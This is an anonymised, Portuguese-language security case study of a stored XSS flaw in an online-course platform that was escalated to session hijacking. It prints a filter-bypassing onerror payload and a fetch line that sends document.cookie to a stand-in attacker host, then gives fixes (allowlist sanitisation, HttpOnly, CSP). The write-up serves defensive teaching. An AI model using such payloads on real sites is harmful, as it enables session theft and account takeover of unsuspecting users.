# Estudo de Caso: Stored XSS → Session Hijacking via Roubo de JWT

![Severidade](https://img.shields.io/badge/Severidade-Crítica-F2685A?style=flat-square&labelColor=0A0F17)
![Classe](https://img.shields.io/badge/Stored_XSS-Session_Hijacking-35E0C9?style=flat-square&labelColor=0A0F17)
![CWE](https://img.shields.io/badge/CWE--79-Stored_XSS-F5B84E?style=flat-square&labelColor=0A0F17)

> **Aviso:** estudo de caso educacional. Domínio, nomes de produto, IDs e **tokens de sessão
> reais** capturados durante o teste foram removidos ou substituídos por valores genéricos.
> Nenhuma informação que identifique o alvo é divulgada.

| | |
|---|---|
| **Classe** | Cross-Site Scripting (Armazenado) |
| **Impacto encadeado** | Session Hijacking (roubo de JWT de sessão) |
| **CWE** | CWE-79 (Stored XSS) · CWE-116 (Improper Encoding/Escaping of Output) |
| **Contexto** | Plataforma SaaS de cursos online, com área de membros multiusuário |
| **Interação necessária** | Nenhuma (dispara ao abrir a aula) |
| **Severidade estimada** | Crítica |

---

## O cenário

A plataforma permitia que um usuário com papel de **produtor** criasse cursos com módulos e
aulas. Cada aula tinha um campo **"Descrição"** com editor de texto rico (formatação HTML),
exibido depois para **co-produtores e alunos** dentro da área de membros.

Esse é o ingrediente perfeito para XSS armazenado: entrada controlada por um usuário,
renderizada como HTML para outros usuários.

---

## O raciocínio

O editor aparentava ter proteção: ao inserir `<script>alert(1)</script>` na descrição, a tag
era **encodada** (`&lt;script&gt;...`) e não executava. À primeira vista, protegido.

Mas o filtro tratava apenas a string `script`. A pergunta natural foi: *"o filtro bloqueia a
tag `<script>`, mas e outros vetores de execução que não dependem dela?"* — XSS não precisa de
`<script>`. Bastava um elemento com handler de evento.

---

## A exploração

**1. Bypass do filtro.** Interceptando a requisição de salvamento em um proxy (Burp Suite), o
payload encodado foi substituído por um vetor que não usa a tag `<script>`, e sim um evento
`onerror` em uma imagem inválida:

```html
<img src=x onerror=alert(document.cookie)>
```

O servidor armazenou o payload sem sanitização adequada. A partir daí, **toda vez** que a aula
era aberta — pelo produtor ao editar, por co-produtores, ou por qualquer aluno na área de
membros — o script executava, exibindo o cookie de sessão (um **JWT**).

**2. Escalando de PoC para ataque real.** Um `alert(document.cookie)` prova o XSS, mas o
impacto real vem da **exfiltração**. Trocando o payload para um `fetch` a um servidor
controlado pelo atacante:

```html
<img src=x onerror="fetch('http://ATACANTE/steal?cookie=' + document.cookie)">
```

Ao abrir a aula, nenhum pop-up aparece — só uma imagem quebrada, discreta. Nos bastidores, o
cookie de sessão de qualquer usuário que abrisse a aula era enviado ao servidor do atacante.
Um servidor HTTP simples (Python) do lado do atacante registrava os tokens recebidos.

---

## Impacto

Como os tokens de sessão (JWT) ficavam acessíveis via `document.cookie`, o XSS resultava em
**sequestro de sessão** de qualquer usuário que abrisse a aula:

- Roubo de sessão de **alunos e co-produtores** → comprometimento de contas.
- Um produtor mal-intencionado poderia atrair vítimas para a aula (divulgação, suporte,
  anúncios) e coletar sessões em massa, sem qualquer interação da vítima além de abrir a página.
- Potencial dano financeiro e reputacional para o provedor.

A causa raiz do impacto máximo: tokens de sessão acessíveis por JavaScript (sem `HttpOnly`),
combinados com falha de sanitização da entrada.

---

## Correção recomendada

- **Sanitizar/escapar a saída** do campo de descrição no servidor, com uma allowlist de tags e
  atributos (ex.: biblioteca tipo DOMPurify), em vez de bloquear apenas a string `script`.
- Bloquear atributos de evento (`onerror`, `onload`, etc.) e `src`/`href` perigosos.
- Marcar os cookies de sessão como **`HttpOnly`** — assim, mesmo com um XSS, o token não fica
  acessível via `document.cookie`.
- Aplicar **Content Security Policy (CSP)** para restringir execução de scripts inline e
  destinos de `fetch`.

---

## Aprendizado

Um filtro que bloqueia só a palavra `script` dá falsa sensação de segurança — XSS tem muitos
vetores além da tag `<script>`, e handlers de evento como `onerror` são um clássico de bypass.
E o salto de `alert(1)` para exfiltração real via `fetch` é o que separa uma PoC de um ataque:
demonstra o impacto de negócio de verdade. Por fim, o caso reforça uma defesa em camadas —
sanitização **e** `HttpOnly` **e** CSP; se qualquer uma estivesse no lugar, o impacto cairia
drasticamente.

---

<sub>Estudo de caso anonimizado por (V1z4rdExec) · sem divulgação de alvo real · fins educacionais.</sub>
